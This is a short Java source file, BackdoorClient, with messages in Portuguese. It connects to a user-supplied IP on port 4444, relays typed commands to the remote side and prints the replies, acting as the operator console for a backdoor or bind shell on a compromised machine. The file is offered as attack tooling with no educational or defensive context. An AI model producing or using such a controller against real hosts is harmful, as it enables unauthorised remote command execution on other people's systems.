import java.io.*;
import java.net.*;

public class BackdoorClient {
    private static final int PORT = 4444;
    
    public static void main(String[] args) {
        if (args.length != 1) {
            System.out.println("Uso: java BackdoorClient <IP>");
            return;
        }
        
        try (Socket socket = new Socket(args[0], PORT);
             BufferedReader in = new BufferedReader(
                 new InputStreamReader(socket.getInputStream()));
             PrintWriter out = new PrintWriter(socket.getOutputStream(), true);
             BufferedReader consoleReader = new BufferedReader(
                 new InputStreamReader(System.in))) {
            
            System.out.println("Conectado! Digite 'exit' para sair.");
            
            Thread receiver = new Thread(() -> {
                try {
                    String response;
                    while ((response = in.readLine()) != null) {
                        System.out.println(response);
                    }
                } catch (IOException e) {
                    System.err.println("Conexão perdida");
                }
            });
            receiver.setDaemon(true);
            receiver.start();
            
            String command;
            while ((command = consoleReader.readLine()) != null) {
                out.println(command);
                if (command.equalsIgnoreCase("exit")) break;
            }
            
        } catch (IOException e) {
            System.err.println("Erro: " + e.getMessage());
        }
    }
}